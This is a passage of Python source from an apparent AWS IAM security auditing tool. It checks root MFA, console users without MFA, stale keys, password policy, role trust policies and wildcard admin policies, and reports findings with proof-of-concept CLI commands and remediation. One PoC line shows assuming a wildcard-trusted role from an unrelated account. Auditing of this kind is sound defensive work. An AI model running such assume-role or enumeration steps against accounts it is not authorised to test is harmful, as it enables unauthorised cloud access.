                    "containment option short of AWS Support."
                ),
                poc="\n".join(
                    [
                        "aws iam generate-credential-report",
                        "aws iam get-credential-report --query Content --output text | base64 -d "
                        "| head -2",
                        "# observed for <root_account>:",
                    ]
                    + [f"#   {issue}" for issue in root_issues]
                ),
                validation_steps=[
                    "the AWS-generated IAM credential report was retrieved and parsed",
                    "the <root_account> row reports the conditions listed above",
                ],
                remediation=(
                    "Enable a hardware MFA device on the root user, delete all root access keys, "
                    "store the root password in a break-glass process that requires two people, "
                    "and alert on any root sign-in through CloudTrail."
                ),
                evidence=[result.evidence] if result.evidence else [],
                references=IAM_REFERENCES,
                details={"issues": root_issues},
            )
        )
        report.record("iam:root-account", Outcome.VULNERABLE, "; ".join(root_issues))
    else:
        report.record(
            "iam:root-account", Outcome.NOT_VULNERABLE,
            "root has MFA enabled, no active access keys and no recent sign-in",
        )

    if no_mfa:
        report.add(
            Finding(
                check_id="IAM-CONSOLE-USERS-WITHOUT-MFA",
                title="IAM users have console access without MFA",
                target=ctx.target.raw,
                resource=f"aws-account:{report.facts.get('account_id', 'unknown')}",
                service="IAM",
                severity=Severity.HIGH,
                confidence=Confidence.CONFIRMED,
                cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:N",
                summary=(
                    f"{len(no_mfa)} IAM user(s) can sign in to the console with a password and "
                    f"no second factor: {', '.join(no_mfa[:10])}"
                    + (f" (+{len(no_mfa) - 10} more)" if len(no_mfa) > 10 else "")
                ),
                impact=(
                    "A password is the only thing between an attacker and these identities, so "
                    "credential stuffing against reused passwords, phishing of the AWS sign-in "
                    "page, and infostealer malware on a developer laptop all convert directly "
                    "into console access. Console access then inherits whatever the user is "
                    "permitted to do, and combines with any privilege-escalation path reported "
                    "elsewhere in this assessment."
                ),
                poc=(
                    "aws iam get-credential-report --query Content --output text | base64 -d | "
                    "awk -F, '$4==\"true\" && $8!=\"true\" {print $1}'"
                ),
                validation_steps=[
                    "the credential report lists these users with password_enabled=true and "
                    "mfa_active=false",
                ],
                remediation=(
                    "Require MFA for console access with an IAM policy condition on "
                    "aws:MultiFactorAuthPresent, and migrate human access to IAM Identity Center "
                    "with enforced MFA rather than long-lived IAM users."
                ),
                evidence=[result.evidence] if result.evidence else [],
                references=IAM_REFERENCES,
                details={"users": no_mfa},
            )
        )
        report.record("iam:console-mfa", Outcome.VULNERABLE, f"{len(no_mfa)} console user(s) without MFA")
    else:
        report.record("iam:console-mfa", Outcome.NOT_VULNERABLE, "all console users have MFA")

    if stale_keys or unused_keys:
        report.add(
            Finding(
                check_id="IAM-STALE-ACCESS-KEYS",
                title="Long-lived IAM access keys are stale or unused",
                target=ctx.target.raw,
                resource=f"aws-account:{report.facts.get('account_id', 'unknown')}",
                service="IAM",
                severity=Severity.MEDIUM,
                confidence=Confidence.CONFIRMED,
                summary=(
                    f"{len(stale_keys)} access key(s) are older than {stale_days} days and "
                    f"{len(unused_keys)} active key(s) have never been used."
                ),
                impact=(
                    "Every long-lived key is a credential that can leak into a repository, a "
                    "container image, a CI log or a laptop backup, and an old key has had more "
                    "time and more places to leak from. Keys that were created and never used "
                    "are the worst case: nobody would notice them being used by someone else, "
                    "because there is no legitimate usage pattern to deviate from."
                ),
                poc=(
                    "aws iam get-credential-report --query Content --output text | base64 -d\n"
                    "# keys flagged:\n"
                    + "\n".join(f"#   {item}" for item in (stale_keys + unused_keys)[:15])
                ),
                validation_steps=[
                    "access key age and last-used dates were read from the AWS credential report",
                ],
                remediation=(
                    "Delete unused keys, rotate keys older than 90 days, and replace static "
                    "keys with IAM roles: instance profiles for EC2, task roles for ECS, "
                    "IRSA for EKS and OIDC federation for CI/CD pipelines."
                ),
                evidence=[result.evidence] if result.evidence else [],
                references=IAM_REFERENCES,
                details={"stale": stale_keys, "unused": unused_keys},
            )
        )
        report.record(
            "iam:key-rotation", Outcome.VULNERABLE,
            f"{len(stale_keys)} stale, {len(unused_keys)} never-used key(s)",
        )
    else:
        report.record("iam:key-rotation", Outcome.NOT_VULNERABLE, "no stale or unused access keys")


def check_password_policy(ctx: CheckContext, report: TargetReport, api: AwsApi) -> None:
    result = api.query("iam", "us-east-1", "GetAccountPasswordPolicy")
    account = report.facts.get("account_id", "unknown")

    if result.error_code == "NoSuchEntity":
        report.add(
            Finding(
                check_id="IAM-NO-PASSWORD-POLICY",
                title="Account has no IAM password policy",
                target=ctx.target.raw,
                resource=f"aws-account:{account}",
                service="IAM",
                severity=Severity.MEDIUM,
                confidence=Confidence.CONFIRMED,
                summary="iam:GetAccountPasswordPolicy reports NoSuchEntity: no policy is configured.",
                impact=(
                    "Without a policy, IAM users may set passwords as short as six characters "
                    "with no complexity or reuse constraints, which makes console credentials "
                    "practical to guess or crack offline if a hash is ever exposed. Combined "
                    "with any console user lacking MFA, this is a direct path to authenticated "
                    "access."
                ),
                poc="aws iam get-account-password-policy   # NoSuchEntity",
                validation_steps=["the API reports that no password policy exists"],
                remediation=(
                    "Set a password policy requiring at least 14 characters, all character "
                    "classes, 90-day rotation and 24-password reuse prevention - or move human "
                    "sign-in to IAM Identity Center and remove IAM user passwords entirely."
                ),
                evidence=[result.evidence] if result.evidence else [],
                references=IAM_REFERENCES,
            )
        )
        report.record("iam:password-policy", Outcome.VULNERABLE, "no password policy configured")
        return

    if not result.ok:
        report.record(
            "iam:password-policy", Outcome.INCONCLUSIVE, result.describe_failure(),
            [result.evidence] if result.evidence else [],
        )
        return

    policy = unwrap(result.data, "GetAccountPasswordPolicyResult", "PasswordPolicy") or {}
    weaknesses: List[str] = []
    minimum = int(policy.get("MinimumPasswordLength", 6) or 6)
    if minimum < 14:
        weaknesses.append(f"minimum length is {minimum}, below the recommended 14")
    for field_name, label in (
        ("RequireUppercaseCharacters", "uppercase characters"),
        ("RequireLowercaseCharacters", "lowercase characters"),
        ("RequireNumbers", "numbers"),
        ("RequireSymbols", "symbols"),
    ):
        if str(policy.get(field_name, "false")).lower() != "true":
            weaknesses.append(f"does not require {label}")
    if not policy.get("PasswordReusePrevention"):
        weaknesses.append("allows password reuse")
    if not policy.get("MaxPasswordAge"):
        weaknesses.append("passwords never expire")

    if not weaknesses:
        report.record("iam:password-policy", Outcome.NOT_VULNERABLE, "password policy meets the baseline")
        return

    report.add(
        Finding(
            check_id="IAM-WEAK-PASSWORD-POLICY",
            title="IAM password policy is weaker than the baseline",
            target=ctx.target.raw,
            resource=f"aws-account:{account}",
            service="IAM",
            severity=Severity.LOW,
            confidence=Confidence.CONFIRMED,
            summary="The account password policy " + "; ".join(weaknesses) + ".",
            impact=(
                "Weak password requirements lower the cost of guessing console credentials and "
                "raise the chance that an AWS password matches one already exposed in a public "
                "breach corpus. The exposure is bounded by MFA coverage: it matters most for "
                "exactly those users this assessment reports as having no second factor."
            ),
            poc="aws iam get-account-password-policy",
            validation_steps=["the returned PasswordPolicy document was compared to the baseline"],
            remediation=(
                "Require at least 14 characters, all four character classes, expiry and reuse "
                "prevention."
            ),
            evidence=[result.evidence] if result.evidence else [],
            references=IAM_REFERENCES,
            details={"weaknesses": weaknesses, "policy": policy},
        )
    )
    report.record("iam:password-policy", Outcome.VULNERABLE, "; ".join(weaknesses))


def check_role_trust_policies(ctx: CheckContext, report: TargetReport, api: AwsApi) -> None:
    """Roles whose trust policy lets principals outside the account assume them."""
    roles, failure = api.paginate_query(
        "iam", "us-east-1", "ListRoles", ("ListRolesResult", "Roles")
    )
    if failure is not None:
        report.record(
            "iam:role-trust-policies",
            Outcome.INCONCLUSIVE if failure.denied else Outcome.ERROR,
            f"could not enumerate roles ({failure.describe_failure()})",
        )
        return

    account = report.facts.get("account_id", "")
    wide_open: List[Tuple[str, str]] = []
    cross_account: List[Tuple[str, str]] = []

    for role in roles:
        if not isinstance(role, dict):
            continue
        name = role.get("RoleName", "?")
        document = _decode_policy(role.get("AssumeRolePolicyDocument", ""))
        for statement in _statements(document):
            if statement.get("Effect") != "Allow":
                continue
            principal = statement.get("Principal")
            values: List[str] = []
            if isinstance(principal, dict):
                for key, value in principal.items():
                    if key in ("AWS", "Federated"):
                        values.extend(str(item) for item in as_list(value))
            elif isinstance(principal, str):
                values.append(principal)

            for value in values:
                if value == "*":
                    if not statement.get("Condition"):
                        wide_open.append((name, "Principal \"*\" with no condition"))
                    continue
                match = re.match(r"^arn:aws[a-z-]*:iam::(\d{12}):", value)
                if match and account and match.group(1) != account:
                    condition = statement.get("Condition", {})
                    has_external_id = "sts:ExternalId" in json.dumps(condition)
                    if not has_external_id:
                        cross_account.append(
                            (name, f"trusts external account {match.group(1)} with no ExternalId")
                        )

    report.facts["iam_roles"] = len(roles)

    if wide_open:
        report.add(
            Finding(
                check_id="IAM-ROLE-TRUSTS-EVERYONE",
                title="IAM role can be assumed by any AWS principal",
                target=ctx.target.raw,
                resource=f"aws-account:{account}",
                service="IAM",
                severity=Severity.CRITICAL,
                confidence=Confidence.CONFIRMED,
                cvss_vector="CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:H",
                summary=(
                    f"{len(wide_open)} role(s) have a trust policy allowing sts:AssumeRole from "
                    "Principal \"*\" with no restricting condition: "
                    + ", ".join(name for name, _ in wide_open[:8])
                ),
                impact=(
                    "Anyone with any AWS account - which costs nothing to create - can assume "
                    "these roles and inherit every permission attached to them. There is no "
                    "authentication boundary left: the role is effectively public. If any such "
                    "role carries administrative or data-access policies, the account is open "
                    "to the internet at large, and the resulting CloudTrail entries will show a "
                    "foreign account id that has no business relationship with the organisation."
                ),
                poc="\n".join(
                    [
                        "aws iam list-roles --query 'Roles[].[RoleName,AssumeRolePolicyDocument]'",
                        "# roles with an unconditional wildcard principal:",
                    ]
                    + [f"#   {name}: {reason}" for name, reason in wide_open[:8]]
                    + ["", "# from any unrelated AWS account:",
                       "aws sts assume-role --role-arn <role-arn> --role-session-name s"]
                ),
                validation_steps=[
                    "each role trust document was parsed and found to allow sts:AssumeRole for "
                    "Principal \"*\"",
                    "no Condition element constrains the wildcard",
                ],
                remediation=(
                    "Replace the wildcard with the specific account, role or federated identity "
                    "ARNs that must assume the role. If the role exists for a third party, "
                    "require an sts:ExternalId condition."
                ),
                evidence=[],
                references=IAM_REFERENCES,
                details={"roles": [name for name, _ in wide_open]},
            )
        )
        report.record("iam:role-trust-policies", Outcome.VULNERABLE, f"{len(wide_open)} wide-open role(s)")
    elif cross_account:
        report.add(
            Finding(
                check_id="IAM-CROSS-ACCOUNT-ROLE-NO-EXTERNAL-ID",
                title="Cross-account role trust has no ExternalId condition",
                target=ctx.target.raw,
                resource=f"aws-account:{account}",
                service="IAM",
                severity=Severity.MEDIUM,
                confidence=Confidence.CONFIRMED,
                summary=(
                    f"{len(cross_account)} role(s) trust an external AWS account without "
                    "requiring sts:ExternalId: "
                    + ", ".join(name for name, _ in cross_account[:8])
                ),
                impact=(
                    "This is the confused-deputy condition AWS documents for third-party access. "
                    "If the trusted party is a vendor who manages many customers, any other "
                    "customer of that vendor who can persuade it to assume a role ARN can reach "
                    "into this account, because nothing ties the assumption to this specific "
                    "relationship."
                ),
                poc="aws iam get-role --role-name <role> --query Role.AssumeRolePolicyDocument",
                validation_steps=[
                    "the trust policy names an account id outside this account",
                    "no sts:ExternalId condition is present in the statement",
                ],
                remediation=(
                    "Add a Condition requiring sts:ExternalId with a value unique to this "
                    "relationship, generated by the trusting account and shared out of band."
                ),
                evidence=[],
                references=IAM_REFERENCES,
                details={"roles": [f"{name}: {reason}" for name, reason in cross_account]},
            )
        )
        report.record(
            "iam:role-trust-policies", Outcome.VULNERABLE,
            f"{len(cross_account)} cross-account role(s) without ExternalId",
        )
    else:
        report.record(
            "iam:role-trust-policies", Outcome.NOT_VULNERABLE,
            f"all {len(roles)} role trust policies name specific principals",
        )


def check_admin_policies(ctx: CheckContext, report: TargetReport, api: AwsApi) -> None:
    """Customer-managed policies that grant Action:* on Resource:*."""
    policies, failure = api.paginate_query(
        "iam", "us-east-1", "ListPolicies", ("ListPoliciesResult", "Policies"),
        {"Scope": "Local", "OnlyAttached": "true"},
    )
    if failure is not None:
        report.record(
            "iam:wildcard-policies",
            Outcome.INCONCLUSIVE if failure.denied else Outcome.ERROR,
            f"could not enumerate policies ({failure.describe_failure()})",
        )
        return

    offenders: List[str] = []
    for policy in policies:
        if not isinstance(policy, dict):
            continue
        arn = policy.get("Arn")
        version = policy.get("DefaultVersionId")
        if not arn or not version:
            continue
        body = api.query(
            "iam", "us-east-1", "GetPolicyVersion", {"PolicyArn": arn, "VersionId": version}
        )
        document = _decode_policy(
            unwrap(body.data, "GetPolicyVersionResult", "PolicyVersion", "Document") or ""
        )
        for statement in _statements(document):
            if statement.get("Effect") != "Allow":
                continue
            actions = [str(a) for a in as_list(statement.get("Action"))]
            resources = [str(r) for r in as_list(statement.get("Resource"))]
            if "*" in actions and "*" in resources and not statement.get("Condition"):
                offenders.append(policy.get("PolicyName", arn))
                break

    if not offenders:
        report.record(
            "iam:wildcard-policies", Outcome.NOT_VULNERABLE,
            f"none of the {len(policies)} attached customer-managed policies grant Action:* on Resource:*",
        )
        return

    report.add(
        Finding(
            check_id="IAM-WILDCARD-ADMIN-POLICY",
            title="Customer-managed policy grants unrestricted administrative access",
            target=ctx.target.raw,
            resource=f"aws-account:{report.facts.get('account_id', 'unknown')}",
            service="IAM",
            severity=Severity.MEDIUM,
            confidence=Confidence.CONFIRMED,
            summary=(
                f"{len(offenders)} attached customer-managed policy/policies allow Action \"*\" "
                f"on Resource \"*\" with no condition: {', '.join(offenders[:8])}"
            ),
            impact=(
                "Every principal holding one of these policies is a full administrator, "
                "regardless of what the policy name suggests. That defeats least privilege "
                "across the account: each such identity becomes an equally valuable target, "
                "any one of them being phished or leaked is total account compromise, and the "
                "blast radius of an application bug in a workload holding one of these roles "
                "is the whole account rather than one service."
            ),
            poc=(
                "aws iam list-policies --scope Local --only-attached\n"
                "aws iam get-policy-version --policy-arn <arn> --version-id <v>"
            ),
            validation_steps=[
                "each attached customer-managed policy default version was retrieved and parsed",
                "the listed policies contain an Allow statement with Action \"*\" and Resource \"*\" "
                "and no Condition",
            ],
            remediation=(
                "Replace wildcard grants with the specific actions and resource ARNs each "
                "workload needs. Use IAM Access Analyzer policy generation from CloudTrail "
                "history to derive the real requirement, and apply permission boundaries to "
                "prevent re-introduction."
            ),
            evidence=[],
            references=IAM_REFERENCES,
            details={"policies": offenders},
        )
    )
    report.record("iam:wildcard-policies", Outcome.VULNERABLE, f"{len(offenders)} wildcard admin policy/policies")
